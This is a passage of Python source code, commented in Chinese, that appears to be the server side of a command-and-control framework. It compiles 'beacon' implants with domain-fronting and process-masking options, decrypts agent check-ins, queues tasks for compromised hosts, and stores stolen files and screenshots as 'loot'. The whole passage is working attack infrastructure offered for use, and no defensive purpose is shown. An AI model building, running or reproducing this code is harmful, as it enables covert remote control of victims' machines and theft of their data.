            raise ValueError("未找到 openssl，无法签发证书")

        cid = time.strftime("%Y%m%d_%H%M%S") + "_" + uuid.uuid4().hex[:8]
        d = os.path.join(self.base_dir, cid)
        os.makedirs(d, mode=0o700, exist_ok=True)
        cert_p = os.path.join(d, "cert.pem")
        key_p = os.path.join(d, "key.pem")
        san = [f"IP:{ipa}"]
        if not _is_ip(cn):
            san.append(f"DNS:{cn}")

        base = ["openssl", "req", "-x509", "-newkey", f"rsa:{bits}", "-nodes",
                "-days", str(days), "-keyout", key_p, "-out", cert_p, "-subj", f"/CN={cn}"]
        ext = ["-addext", "subjectAltName=" + ",".join(san),
               "-addext", "basicConstraints=critical,CA:FALSE",
               "-addext", "keyUsage=critical,digitalSignature,keyEncipherment",
               "-addext", "extendedKeyUsage=serverAuth"]
        r = subprocess.run(base + ext, capture_output=True, text=True, timeout=60)
        if r.returncode != 0:
            # 老版本 OpenSSL 不支持 -addext，回退到临时配置文件
            cnf = os.path.join(d, "req.cnf")
            with open(cnf, "w", encoding="utf-8") as f:
                f.write("[req]\ndistinguished_name=dn\nx509_extensions=v3\nprompt=no\n"
                        f"[dn]\nCN={cn}\n[v3]\nsubjectAltName={','.join(san)}\n"
                        "basicConstraints=critical,CA:FALSE\n"
                        "keyUsage=critical,digitalSignature,keyEncipherment\n"
                        "extendedKeyUsage=serverAuth\n")
            r2 = subprocess.run([c for c in base if c not in ("-addext",)] + ["-config", cnf],
                                capture_output=True, text=True, timeout=60)
            if r2.returncode != 0:
                shutil.rmtree(d, ignore_errors=True)
                raise ValueError("openssl 签发失败: " + (r2.stderr or r.stderr or "")[-400:])
        try:
            os.chmod(key_p, 0o600)
        except OSError:
            pass

        fp = self._fingerprint(cert_p)
        not_after = self._enddate(cert_p)
        meta = {"id": cid, "cn": cn, "san": san, "bits": bits, "days": days,
                "sha256": fp, "not_after": not_after, "created": time.time(),
                "cert": os.path.join("certs", cid, "cert.pem"),
                "key": os.path.join("certs", cid, "key.pem")}
        with open(self._meta_path(cid), "w", encoding="utf-8") as f:
            json.dump(meta, f, ensure_ascii=False, indent=2)
        return meta

    @staticmethod
    def _fingerprint(cert_p):
        r = subprocess.run(["openssl", "x509", "-in", cert_p, "-noout", "-fingerprint", "-sha256"],
                           capture_output=True, text=True, timeout=30)
        s = (r.stdout or "").strip()
        if "=" in s:
            s = s.split("=", 1)[1]
        return s.replace(":", "").strip().upper()

    @staticmethod
    def _enddate(cert_p):
        r = subprocess.run(["openssl", "x509", "-in", cert_p, "-noout", "-enddate"],
                           capture_output=True, text=True, timeout=30)
        s = (r.stdout or "").strip()
        return s.split("=", 1)[1] if "=" in s else ""

    def delete(self, cid):
        meta = self.get(cid)
        if not meta:
            return False
        shutil.rmtree(os.path.join(self.base_dir, cid), ignore_errors=True)
        return True


def _is_ip(s):
    try:
        ipaddress.ip_address(s)
        return True
    except ValueError:
        return False


# =============================================================================
# 构建管理
# =============================================================================

class BuildManager:
    def __init__(self, base_dir, ctx):
        self.base_dir = base_dir
        os.makedirs(base_dir, exist_ok=True)
        self.ctx = ctx
        self.jobs = {}
        self.lock = threading.Lock()
        self.sem = threading.Semaphore(1)

    def create(self, resolved, out_name, src):
        jid = time.strftime("%Y%m%d_%H%M%S") + "_" + uuid.uuid4().hex[:6]
        jd = os.path.join(self.base_dir, jid)
        os.makedirs(jd, exist_ok=True)
        out = os.path.join(jd, out_name or "beacon")
        argv = build_argv(resolved, src, out)
        job = {
            "id": jid, "status": "queued", "created": time.time(), "started": 0, "ended": 0,
            "argv": argv, "out": out, "log": [], "log_bytes": 0, "sha256": "", "size": 0,
            "err": "", "params": {k: resolved.get(k) for k in
                                  ("front_host", "sni_host", "front_path", "c2_port", "tls", "proc_mask")},
            "kdf_fp": kdf_fp(resolved.get("salt") or "", resolved.get("sni_host") or ""),
        }
        with self.lock:
            self.jobs[jid] = job
        threading.Thread(target=self._run, args=(jid, src), daemon=True).start()
        return job

    def get(self, jid):
        with self.lock:
            return self.jobs.get(jid)

    def list(self):
        with self.lock:
            return sorted(self.jobs.values(), key=lambda j: j["created"], reverse=True)[:20]

    def _append_log(self, job, text):
        if not text:
            return
        with self.lock:
            job["log"].append(text)
            job["log_bytes"] += len(text)
            while job["log_bytes"] > 65536 and len(job["log"]) > 1:
                job["log_bytes"] -= len(job["log"].pop(0))

    def _run(self, jid, src):
        job = self.jobs.get(jid)
        if not job:
            return
        timeout = int(self.ctx.cfg.get("build.timeout", 120))
        with self.sem:
            job["status"] = "running"
            job["started"] = time.time()
            jobdir = os.path.dirname(job["out"])
            try:
                kwargs = {}
                if os.name != "nt":
                    kwargs["start_new_session"] = True
                proc = subprocess.Popen(job["argv"], cwd=BASE, stdout=subprocess.PIPE,
                                        stderr=subprocess.STDOUT, text=True, errors="replace",
                                        bufsize=1, **kwargs)

                def reader():
                    try:
                        for line in proc.stdout:
                            self._append_log(job, line)
                    except Exception:
                        pass

                rt = threading.Thread(target=reader, daemon=True)
                rt.start()
                try:
                    rc = proc.wait(timeout=timeout)
                except subprocess.TimeoutExpired:
                    if os.name != "nt":
                        try:
                            os.killpg(os.getpgid(proc.pid), 9)
                        except Exception:
                            pass
                    else:
                        proc.kill()
                    proc.wait()
                    job["status"] = "timeout"
                    job["err"] = f"编译超时（{timeout}s）"
                    job["ended"] = time.time()
                    return
                rt.join(1.0)
                if rc != 0:
                    job["status"] = "failed"
                    job["err"] = "gcc 返回 %d" % rc
                else:
                    job["status"] = "ok"
                    with open(job["out"], "rb") as f:
                        data = f.read()
                    job["size"] = len(data)
                    job["sha256"] = hashlib.sha256(data).hexdigest()
                    try:
                        os.chmod(job["out"], 0o755)
                    except OSError:
                        pass
            except FileNotFoundError:
                job["status"] = "failed"
                job["err"] = "未找到 gcc，请先安装"
            except Exception as e:
                job["status"] = "failed"
                job["err"] = f"{type(e).__name__}: {e}"
            finally:
                job["ended"] = time.time()
                try:
                    with open(os.path.join(jobdir, "meta.json"), "w", encoding="utf-8") as f:
                        json.dump({k: job[k] for k in ("id", "status", "created", "started", "ended",
                                                       "sha256", "size", "err", "params", "kdf_fp")},
                                  f, ensure_ascii=False, indent=2)
                except OSError:
                    pass

    def cancel(self, jid):
        job = self.get(jid)
        if not job or job["status"] not in ("queued", "running"):
            return False
        job["status"] = "canceled"
        job["err"] = "已取消"
        return True

    def delete(self, jid):
        job = self.get(jid)
        if not job:
            return False
        shutil.rmtree(os.path.dirname(job["out"]), ignore_errors=True)
        with self.lock:
            self.jobs.pop(jid, None)
        return True


# =============================================================================
# 服务器控制器（热参数 / 重绑）
# =============================================================================

class Controller:
    def __init__(self, cfg, ctx):
        self.cfg = cfg
        self.ctx = ctx
        self.srv = None
        self.thread = None
        self.lock = threading.Lock()
        self.gen = 0
        self.applied = 0
        self.pending = None
        self.last_error = ""
        self.wake = threading.Event()
        self.stop = False
        self.port = 0

    def build_server(self, cfg):
        host = cfg.get("server.bind_ip", "0.0.0.0")
        port = int(cfg.get("server.port", 8080))
        if not _is_ip(host):
            raise ValueError("监听地址必须是 IP")
        srv = ThreadingHTTPServer((host, port), C2Handler)
        srv.daemon_threads = True
        srv.ctx = self.ctx
        if cfg.get("server.tls"):
            cert = self._abs(cfg.get("server.cert", "cert.pem"))
            key = self._abs(cfg.get("server.key", "key.pem"))
            if not (os.path.exists(cert) and os.path.exists(key)):
                srv.server_close()
                raise FileNotFoundError(f"证书不存在: {cert}")
            ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
            ctx.load_cert_chain(cert, key)
            try:
                ctx.minimum_version = ssl.TLSVersion.TLSv1_2
            except Exception:
                pass
            srv.socket = ctx.wrap_socket(srv.socket, server_side=True)
        return srv

    @staticmethod
    def _abs(p):
        return p if os.path.isabs(p) else os.path.join(BASE, p)

    def start(self):
        self.srv = self.build_server(self.cfg)
        self.port = self.srv.server_address[1]
        self.thread = threading.Thread(target=self.srv.serve_forever,
                                       kwargs={"poll_interval": 0.2}, daemon=True)
        self.thread.start()
        self.applied = self.gen

    def _restart(self, new_data):
        old = self.cfg.data
        if self.srv:
            self.srv.shutdown()
            self.srv.server_close()
            self.srv = None
        self.cfg.data = new_data
        try:
            srv = self.build_server(self.cfg)
        except Exception:
            # 回滚：先恢复旧配置再尝试重新监听
            self.cfg.data = old
            try:
                srv = self.build_server(self.cfg)
            except Exception as e2:
                notify(f"[!!] 回滚也失败（{e2}），进程退出，等待外部守护重启")
                os._exit(3)
            self.srv = srv
            self.port = srv.server_address[1]
            self.thread = threading.Thread(target=srv.serve_forever,
                                           kwargs={"poll_interval": 0.2}, daemon=True)
            self.thread.start()
            raise
        self.srv = srv
        self.port = srv.server_address[1]
        self.thread = threading.Thread(target=srv.serve_forever,
                                       kwargs={"poll_interval": 0.2}, daemon=True)
        self.thread.start()
        self.applied = self.gen

    def request_rebind(self, new_data):
        with self.lock:
            self.pending = copy.deepcopy(new_data)
            self.gen += 1
            gen = self.gen
        self.wake.set()
        return gen

    def worker(self):
        while not self.stop:
            self.wake.wait(1.0)
            if self.stop:
                break
            with self.lock:
                data = self.pending
                self.pending = None
            if data is None:
                continue
            try:
                self._restart(data)
                self.cfg.save()
                self.last_error = ""
                notify(f"[cfg] 监听已切换: {self.cfg.get('server.bind_ip')}:{self.port} "
                       f"(gen {self.applied})")
            except Exception as e:
                self.last_error = f"{type(e).__name__}: {e}"
                notify(f"[!] 重绑失败，已回滚: {self.last_error}")

    def apply_hot(self, new_data):
        """热参数：token / sni / salt 等，不重建 socket"""
        self.cfg.data = new_data
        self.cfg.save()
        self.gen += 1
        self.applied = self.gen

    def shutdown(self):
        self.stop = True
        self.wake.set()
        if self.srv:
            self.srv.shutdown()
            self.srv.server_close()


# =============================================================================
# 输出
# =============================================================================

_cli_active = False


def notify(msg):
    try:
        sys.stdout.write("\r" + msg + "\n")
        if _cli_active:
            sys.stdout.write("C2> ")
        sys.stdout.flush()
    except Exception:
        pass


# =============================================================================
# HTTP 处理器
# =============================================================================

class C2Handler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"
    timeout = 65
    server_version = "3c"
    sys_version = ""

    _MIME = {
        ".html": "text/html; charset=utf-8", ".css": "text/css; charset=utf-8",
        ".js": "application/javascript; charset=utf-8", ".svg": "image/svg+xml",
        ".png": "image/png", ".ico": "image/x-icon", ".json": "application/json",
        ".woff": "font/woff", ".woff2": "font/woff2",
    }

    # ---------- 基础工具 ----------

    def log_message(self, fmt, *args):
        pass

    @property
    def ctx(self):
        return self.server.ctx

    def _safe_write(self, data):
        try:
            self.wfile.write(data)
        except (ConnectionAbortedError, ConnectionResetError, BrokenPipeError, OSError, socket.timeout):
            pass

    def _send_bytes(self, data, ctype, code=200, extra=None):
        self.send_response(code)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(data)))
        self.send_header("Access-Control-Allow-Origin", "*")
        for k, v in (extra or {}).items():
            self.send_header(k, v)
        self.end_headers()
        self._safe_write(data)

    def _json(self, obj, code=200, extra=None):
        return self._send_bytes(json.dumps(obj, ensure_ascii=False).encode("utf-8"),
                                "application/json; charset=utf-8", code, extra)

    def _read_json(self):
        n = int(self.headers.get("Content-Length", 0) or 0)
        if n <= 0:
            return {}
        try:
            raw = self.rfile.read(n)
            return json.loads(raw.decode("utf-8")) if raw else {}
        except (ValueError, OSError):
            return None

    def _client_ip(self):
        if self.ctx.cfg.get("server.trust_proxy"):
            xr = self.headers.get("X-Real-IP") or ""
            if not xr:
                xf = self.headers.get("X-Forwarded-For") or ""
                xr = xf.split(",")[0].strip()
            if xr:
                return xr
        return self.client_address[0]

    def _is_loopback(self):
        try:
            return ipaddress.ip_address(self._client_ip()).is_loopback
        except ValueError:
            return False

    def _admin_gate(self):
        """返回 None 表示通过，否则返回错误响应已发送"""
        if self._is_loopback():
            return None
        tok = self.ctx.cfg.get("server.admin_token") or ""
        if not tok:
            self._json({"error": "admin_disabled",
                        "detail": "管理接口仅限本机；远程访问请先设置 admin_token"}, 503)
            return True
        got = self.headers.get("X-Admin-Token") or ""
        if not got:
            got = parse_qs(urlparse(self.path).query).get("_t", [""])[0]
        if not hmac.compare_digest(got, tok):
            self._json({"error": "unauthorized"}, 401)
            return True
        return None

    # ---------- 路由 ----------

    def do_GET(self):
        self._handle()

    def do_POST(self):
        self._handle()

    def do_PUT(self):
        self._handle()

    def do_PATCH(self):
        self._handle()

    def do_DELETE(self):
        self._handle()

    def do_OPTIONS(self):
        self.send_response(200)
        self.send_header("Content-Length", "0")
        self.send_header("Access-Control-Allow-Origin", "*")
        self.send_header("Access-Control-Allow-Methods", "GET, POST, PATCH, DELETE, OPTIONS")
        self.send_header("Access-Control-Allow-Headers", "Content-Type, X-Admin-Token")
        self.end_headers()

    def _handle(self):
        parsed = urlparse(self.path)
        path = parsed.path
        try:
            if path in ("/api/v1/stream", "/api/v1/events"):
                return self._c2()

            if path == "/api/capabilities":
                return self._api_capabilities()

            if path.startswith("/api/"):
                if self._admin_gate():
                    return

            if path == "/api/status":
                return self._api_status()
            if path == "/api/agents":
                return self._api_agents()
            if path == "/api/cmd":
                return self._api_cmd()
            if path == "/api/result":
                return self._api_result()
            if path == "/api/loot":
                aid = parse_qs(parsed.query).get("agent_id", [""])[0] or None
                return self._json({"loot": self.ctx.loot.list(aid)})
            if path.startswith("/api/loot/"):
                return self._api_loot_item(path[len("/api/loot/"):])
            if path == "/api/params":
                return self._api_params()
            if path == "/api/params/schema":
                return self._api_schema()
            if path == "/api/salt":
                return self._api_salt()
            if path == "/api/salt/rotate":
                return self._api_salt_rotate()
            if path == "/api/tls/certs":
                return self._api_certs()
            if path.startswith("/api/tls/certs/"):
                return self._api_cert_item(path[len("/api/tls/certs/"):])
            if path == "/api/build":
                return self._api_build_create()
            if path == "/api/builds":
                return self._json({"jobs": [self._job_view(j) for j in self.ctx.builds.list()]})
            if path.startswith("/api/build/"):
                return self._api_build_item(path[len("/api/build/"):])

            m = re.match(r"^/api/agents/([^/]+)/tasks$", path)
            if m:
                return self._api_agent_tasks(m.group(1))
            m = re.match(r"^/api/agents/([^/]+)$", path)
            if m:
                return self._api_agent_item(m.group(1))

            # 静态文件
            if path in ("/", ""):
                return self._serve_static("index.html")
            if path.startswith(("/webui/", "/css/", "/js/", "/assets/")):
                return self._serve_static(path)
            return self._send_bytes(b"OK", "text/html")
        except ConnectionError:
            return
        except Exception as e:  # 兜底，避免线程炸掉无响应
            try:
                self._json({"error": "internal", "detail": f"{type(e).__name__}: {e}"}, 500)
            except Exception:
                pass

    # ---------- C2 ----------

    def _decrypt_any(self, enc):
        """按 盐 → 已知 agent → 猜测表 的顺序解密，返回 (agent|None, key, plaintext)"""
        ctx = self.ctx
        cfg = ctx.cfg
        nonce = enc[:CC_NONCE]
        ct = enc[CC_NONCE:len(enc) - POLY_TAG]
        tag = enc[len(enc) - POLY_TAG:]

        salt = ctx.salt
        if salt:
            sk = derive_key(ctx.token, kdf_salt(salt, ctx.sni))
            pt = aead_decrypt(sk, nonce, AAD_STR, ct, tag)
            if pt is not None:
                return None, sk, pt

        for _aid, a in ctx.agents.list():
            pt = aead_decrypt(a.session_key, nonce, AAD_STR, ct, tag)
            if pt is not None:
                return a, a.session_key, pt

        if cfg.get("server.legacy_guess", True):
            token = ctx.token
            sni = ctx.sni
            guesses = ["unknown", "localhost", "ubuntu", "debian", "centos",
                       "kali", "kali-linux", "parrot", "DESKTOP-"]
            eh = cfg.get("server.expected_hostname") or ""
            if eh and eh not in guesses:
                guesses.insert(0, eh)
            for g in guesses:
                sk = derive_key(token, kdf_salt(g, sni))
                pt = aead_decrypt(sk, nonce, AAD_STR, ct, tag)
                if pt is not None:
                    return None, sk, pt
        return None, None, None

    def _c2(self):
        body_len = int(self.headers.get("Content-Length", 0) or 0)
        if body_len > MAX_BODY:
            return self._send_bytes(b"", "text/plain", 413)
        try:
            raw = self.rfile.read(body_len) if body_len > 0 else b""
        except (ConnectionAbortedError, ConnectionResetError, BrokenPipeError, OSError):
            return

        enc = None
        if raw.startswith(b"data="):
            try:
                enc = b64dec(raw[5:].decode())
            except Exception:
                enc = None
        if enc is None and len(raw) >= CC_NONCE + POLY_TAG:
            enc = raw
        if not enc or len(enc) < CC_NONCE + POLY_TAG:
            return self._send_bytes(b"", "text/plain", 400)

        agent, sk, pt = self._decrypt_any(enc)
        if pt is None:
            self.ctx.note_fail(self._client_ip())
            return self._send_bytes(b"", "text/plain", 403)

        msg = parse_msg(pt)
        if msg is None:
            return self._send_bytes(b"", "text/plain", 400)

        mtype, kvs = msg
        if agent is None:
            ident = kvs.get("host") or ("ip:" + self._client_ip())
            aid = hashlib.sha256(ident.encode()).hexdigest()[:32]
            agent, _new = self.ctx.agents.get_or_create(aid, self._client_ip(), sk, kvs)

        agent.last_seen = time.time()
        agent.online = True
        if kvs.get("host"):
            agent.hostname = kvs["host"]

        if mtype == MSG_RESULT and "data" in kvs:
            try:
                inner = b64dec(kvs["data"])
                if len(inner) >= CC_NONCE + POLY_TAG:
                    rn = inner[:CC_NONCE]
                    rc = inner[CC_NONCE:len(inner) - POLY_TAG]
                    rt = inner[len(inner) - POLY_TAG:]
                    rpt = aead_decrypt(agent.session_key, rn, AAD_STR, rc, rt)
                    if rpt is not None:
                        self._route_result(agent, rpt)
            except Exception:
                pass

        task, kind = self.ctx.agents.pop_task(agent.agent_id)
        if task:
            ttype, tkvs = task
            resp = pack_msg(ttype, tkvs)
            agent.pending_result_kind = kind
            agent.pending_result_path = tkvs.get("path")
        else:
            resp = pack_msg(MSG_NOOP)

        nonce = os.urandom(CC_NONCE)
        ct, tag = aead_encrypt(agent.session_key, nonce, AAD_STR, resp)
        body = ("data=" + b64enc(nonce + ct + tag)).encode()
        self._send_bytes(body, "application/x-www-form-urlencoded")

    def _route_result(self, agent, data):
        kind = getattr(agent, "pending_result_kind", "result")
        name = getattr(agent, "pending_result_path", None)
        if kind == "download":
            fname = os.path.basename(name or "download")
            self.ctx.loot.add("download", fname, data, agent.agent_id, agent.hostname)
            notify(f"[loot] DOWNLOAD {fname} ({len(data)}B) from {agent.hostname}")
        elif kind == "screenshot":
            self.ctx.loot.add("screenshot", "screenshot.png", data, agent.agent_id, agent.hostname)
            notify(f"[loot] SCREENSHOT {len(data)}B from {agent.hostname}")
        else:
            self.ctx.agents.add_result(agent.agent_id, {
                "time": time.strftime("%H:%M:%S"), "type": "result",
                "data": data.decode("latin-1", errors="replace")[:4096], "size": len(data)})
            notify(f"[result] {agent.hostname} ({len(data)}B)")
        agent.pending_result_kind = "result"
        agent.pending_result_path = None

    # ---------- 现有 REST ----------

    def _api_capabilities(self):
        cfg = self.ctx.cfg
        src = cfg.get("build.src", "3c_4.0.c")
        return self._json({
            "version": VERSION,
            "features": {"params": True, "certs": bool(shutil.which("openssl")),
                         "build": bool(shutil.which("gcc") and os.path.exists(os.path.join(BASE, src)))},
            "tools": {"gcc": shutil.which("gcc") or "", "openssl": shutil.which("openssl") or "",
                      "strip": shutil.which("strip") or "", "src": src,
                      "src_exists": os.path.exists(os.path.join(BASE, src))},
            "admin_required": (not self._is_loopback()) and bool(cfg.get("server.admin_token")),
        })

    def _api_status(self):
        ctl = self.ctx.ctl
        return self._json({
            "status": "ok", "version": VERSION,
            "agents": len(self.ctx.agents.agents),
            "online": sum(1 for _i, a in self.ctx.agents.list() if a.online),
            "loot": len(self.ctx.loot.index),
            "bind": "%s:%s" % (self.ctx.cfg.get("server.bind_ip"), ctl.port if ctl else self.ctx.cfg.get("server.port")),
            "tls": bool(self.ctx.cfg.get("server.tls")),
            "salt": bool(self.ctx.salt), "kdf_fp": self.ctx.fp(),
            "generation": ctl.gen if ctl else 0,
            "applied_generation": ctl.applied if ctl else 0,
            "last_error": ctl.last_error if ctl else "",
            "decrypt_fail": self.ctx.stats["decrypt_fail"],
            "recent_fail": self.ctx.stats["recent"],
            "time": time.time(),
        })

    def _api_agents(self):
        return self._json({"agents": [a.to_dict() for _i, a in self.ctx.agents.list()]})

    def _api_cmd(self):
        body = self._read_json()
        if body is None:
            return self._json({"error": "bad json"}, 400)
        ok, msg = dispatch_command(self.ctx, body.get("agent_id", ""), body.get("command", ""))
        return self._json({"ok": ok, "msg": msg})

    def _api_result(self):
        q = parse_qs(urlparse(self.path).query)
        aid = q.get("id", q.get("agent_id", [""]))[0]
        fmt = q.get("format", ["json"])[0].lower()
        a = self.ctx.agents.get(aid)
        results = a.results[-200:] if a else []
        if fmt == "csv":
            buf = StringIO()
            w = csv.writer(buf)
            w.writerow(["time", "size", "data"])
            for r in results:
                w.writerow([r.get("time", ""), r.get("size", ""), r.get("data", "")])
            return self._send_bytes(buf.getvalue().encode("utf-8-sig"), "text/csv; charset=utf-8")
        return self._json({"results": results})

    def _api_loot_item(self, item_id):
        if self.command == "DELETE":
            return self._json({"ok": self.ctx.loot.remove(item_id)})
        ent = self.ctx.loot.get(item_id)
        if not ent:
            return self._json({"error": "not found"}, 404)
        try:
            with open(os.path.join(LOOT_DIR, ent["relpath"]), "rb") as f:
                data = f.read()
        except OSError:
            return self._json({"error": "file missing"}, 404)
        ctype = "image/png" if ent["kind"] == "screenshot" else "application/octet-stream"
        disp = "inline" if ent["kind"] == "screenshot" else "attachment"
        return self._send_bytes(data, ctype, extra={
            "Content-Disposition": '%s; filename="%s"' % (disp, os.path.basename(ent["relpath"]))})

    def _api_agent_item(self, agent_id):
        a = self.ctx.agents.get(agent_id)
        if self.command == "DELETE":
            return self._json({"ok": self.ctx.agents.remove(agent_id)})
        if not a:
            return self._json({"error": "not found"}, 404)
        if self.command == "PATCH":
            body = self._read_json()
            if body is None:
                return self._json({"error": "bad json"}, 400)
            if "notes" in body:
                a.notes = str(body["notes"])[:500]
            if "lp" in body:
                try:
                    lp = int(body["lp"])
                    if 30 <= lp <= 86400:
                        a.lp_interval = lp
                        self.ctx.agents.add_task(agent_id, MSG_SLEEP, {"sec": str(lp)})
                except (ValueError, TypeError):
                    pass
        return self._json({"ok": True, "agent": a.to_dict()})

    def _api_agent_tasks(self, agent_id):
        a = self.ctx.agents.get(agent_id)
        if not a:
            return self._json({"error": "not found"}, 404)
        if self.command == "DELETE":
            return self._json({"ok": True, "cleared": self.ctx.agents.clear_tasks(agent_id)})
        if self.command == "GET":
            return self._json({"ok": True, "pending_tasks": [{"type": t, "kvs": k} for t, k in a.tasks]})
        body = self._read_json()
        if body is None:
            return self._json({"error": "bad json"}, 400)
        ok, msg = dispatch_task(self.ctx, agent_id, body)
        if not ok:
            return self._json({"error": msg}, 404 if "not found" in msg else 422)
        return self._json({"ok": True, "msg": msg,
                           "pending_tasks": [{"type": t, "kvs": k} for t, k in a.tasks]})

    # ---------- 参数中心 ----------

    def _redacted_params(self):
        p = copy.deepcopy(self.ctx.cfg.data)
        flags = {}
        for spec in PARAM_SPEC:
            if spec.get("secret"):
                v = dig(p, spec["key"]) or ""
                flags[spec["key"] + "_set"] = bool(v)
                if v:
                    setdig(p, spec["key"], "")
        return p, flags

    def _api_schema(self):
        fields = []
        for spec in PARAM_SPEC:
            item = {k: spec[k] for k in ("key", "group", "label", "type", "affect") if k in spec}
            item["default"] = spec.get("default")
            for k in ("min", "max", "choices", "msg", "hint", "secret", "macro", "max_len"):
                if k in spec:
                    item[k] = spec[k]
            fields.append(item)
        return self._json({"version": VERSION, "fields": fields,
                           "groups": [
                               {"id": "server", "title": "服务端"},
                               {"id": "beacon", "title": "beacon 编译（常用）"},
                               {"id": "beacon.exec", "title": "执行模块资源上限（专家）"},
                           ]})

    def _api_params(self):
        cfg = self.ctx.cfg
        ctl = self.ctx.ctl
        if self.command == "GET":
            params, flags = self._redacted_params()
            return self._json({
                "params": params, "secret_flags": flags,
                "kdf_fp": self.ctx.fp(), "kdf_fp_beacon": kdf_fp(
                    dig(params, "beacon.salt") or self.ctx.salt, dig(params, "beacon.sni_host") or self.ctx.sni),
                "bind": "%s:%s" % (cfg.get("server.bind_ip"), ctl.port if ctl else cfg.get("server.port")),
                "generation": ctl.gen, "applied_generation": ctl.applied,
                "last_error": ctl.last_error,
                "resolved_beacon": resolve_beacon(cfg)[0],
            })
        if self.command != "PUT":
            return self._json({"error": "method not allowed"}, 405)

        body = self._read_json()
        if body is None:
            return self._json({"error": "bad json"}, 400)
        patch = body.get("params", body)
        if not isinstance(patch, dict):
            return self._json({"error": "params must be object"}, 400)

        new_data = copy.deepcopy(cfg.data)
        old_data = cfg.data

        # secret 字段传空字符串 = 保持不变
        pruned = copy.deepcopy(patch)
        for spec in PARAM_SPEC:
            if spec.get("secret"):
                parts = spec["key"].split(".")
                cur = pruned
                for p in parts[:-1]:
                    cur = cur.get(p) if isinstance(cur, dict) else None
                if isinstance(cur, dict) and parts[-1] in cur and cur[parts[-1]] == "":
                    cur.pop(parts[-1])
        deep_merge(new_data, pruned)

        errs = validate_all(new_data)
        if errs:
            return self._json({"error": "validation_failed", "fields": errs}, 422)

        rebind_keys = ("server.bind_ip", "server.port", "server.tls", "server.cert", "server.key")
        need_rebind = any((dig(new_data, k) != dig(old_data, k)) for k in rebind_keys)

        if need_rebind:
            gen = self.ctx.ctl.request_rebind(new_data)
            audit("params.rebind", {"generation": gen,
                                    "bind": dig(new_data, "server.bind_ip"),
                                    "port": dig(new_data, "server.port")}, self._client_ip())
            return self._json({"ok": True, "rebind": True, "generation": gen}, 202)

        self.ctx.ctl.apply_hot(new_data)
        changed = [k for k in _flatten_keys(pruned) if dig(old_data, k) != dig(new_data, k)]
        audit("params.update", {"fields": changed}, self._client_ip())
        return self._json({"ok": True, "rebind": False, "kdf_fp": self.ctx.fp(),
                           "generation": self.ctx.ctl.gen})

    def _api_salt(self):
        cfg = self.ctx.cfg
        if self.command == "GET":
            salt = self.ctx.salt
            return self._json({"configured": bool(salt), "mask": _mask(salt),
                               "kdf_fp": self.ctx.fp(), "sni": self.ctx.sni,
                               "legacy_guess": bool(cfg.get("server.legacy_guess", True)),
                               "updated_at": cfg.get("server.salt_updated_at", "")})
        if self.command != "PUT":
            return self._json({"error": "method not allowed"}, 405)
        body = self._read_json()
        if body is None:
            return self._json({"error": "bad json"}, 400)
        salt = str(body.get("salt", ""))
        msg = validate_value(SPEC_BY_KEY["server.salt"], salt)
        if msg:
            return self._json({"error": "validation_failed",
                               "fields": [{"field": "server.salt", "msg": msg}]}, 422)
        new_data = copy.deepcopy(cfg.data)
        new_data["server"]["salt"] = salt
        new_data["server"]["salt_updated_at"] = time.strftime("%Y-%m-%dT%H:%M:%S")
        self.ctx.ctl.apply_hot(new_data)
        audit("salt.update", {"kdf_fp": self.ctx.fp()}, self._client_ip())
        return self._json({"ok": True, "mask": _mask(salt), "kdf_fp": self.ctx.fp(),
                           "affected_agents": len(self.ctx.agents.agents)})

    def _api_salt_rotate(self):
        if self.command != "POST":
            return self._json({"error": "method not allowed"}, 405)
        body = self._read_json() or {}
        n = int(body.get("length", 32))
        n = max(8, min(64, n))
        salt = os.urandom(n).hex()[:n]
        new_data = copy.deepcopy(self.ctx.cfg.data)
        new_data["server"]["salt"] = salt
        new_data["server"]["salt_updated_at"] = time.strftime("%Y-%m-%dT%H:%M:%S")
        self.ctx.ctl.apply_hot(new_data)
        audit("salt.rotate", {"kdf_fp": self.ctx.fp()}, self._client_ip())
        return self._json({"ok": True, "salt": salt, "mask": _mask(salt), "kdf_fp": self.ctx.fp()})

    # ---------- 证书 ----------

    def _api_certs(self):
        if self.command == "GET":
            active = self.ctx.cfg.get("server.cert", "")
            items = self.ctx.certs.list()
            for it in items:
                it["active"] = (it.get("cert") == active)
            return self._json({"certs": items})
        if self.command != "POST":
            return self._json({"error": "method not allowed"}, 405)
        body = self._read_json()
        if body is None:
            return self._json({"error": "bad json"}, 400)
        try:
            meta = self.ctx.certs.create(body.get("ip", ""), body.get("cn", ""),
                                         int(body.get("days", 365)), int(body.get("bits", 2048)))
        except (ValueError, subprocess.SubprocessError) as e:
            return self._json({"error": "cert_failed", "detail": str(e)}, 422)
        audit("cert.create", {"id": meta["id"], "cn": meta["cn"], "sha256": meta["sha256"]},
              self.client_address[0])
        return self._json({"ok": True, "cert": meta}, 201)

    def _api_cert_item(self, rest):
        parts = rest.split("/")
        cid = parts[0]
        meta = self.ctx.certs.get(cid)
        if not meta:
            return self._json({"error": "not found"}, 404)
        if len(parts) == 1:
            if self.command == "DELETE":
                return self._json({"ok": self.ctx.certs.delete(cid)})
            return self._json({"cert": meta})
        if parts[1] == "cert.pem":
            try:
                with open(os.path.join(CERT_DIR, cid, "cert.pem"), "rb") as f:
                    data = f.read()
            except OSError:
                return self._json({"error": "file missing"}, 404)
            return self._send_bytes(data, "application/x-pem-file", extra={
                "Content-Disposition": 'attachment; filename="cert.pem"'})
        if parts[1] == "activate":
            new_data = copy.deepcopy(self.ctx.cfg.data)
            new_data["server"]["cert"] = meta["cert"]
            new_data["server"]["key"] = meta["key"]
            new_data["server"]["tls"] = True
            gen = self.ctx.ctl.request_rebind(new_data)
            audit("cert.activate", {"id": cid}, self._client_ip())
            return self._json({"ok": True, "rebind": True, "generation": gen}, 202)
        return self._json({"error": "not found"}, 404)

    # ---------- 构建 ----------

    def _job_view(self, job):
        with self.ctx.builds.lock:
            return {
                "id": job["id"], "status": job["status"], "created": job["created"],
                "started": job["started"], "ended": job["ended"],
                "sha256": job["sha256"], "size": job["size"], "err": job["err"],
                "kdf_fp": job["kdf_fp"], "params": job["params"],
                "argv": job["argv"],
                "log": "".join(job["log"])[-8000:],
            }

    def _api_build_create(self):
        if self.command != "POST":
            return self._json({"error": "method not allowed"}, 405)
        body = self._read_json()
        if body is None:
            return self._json({"error": "bad json"}, 400)
        cfg = self.ctx.cfg

        gcc = shutil.which(cfg.get("build.gcc", "gcc"))
        if not gcc:
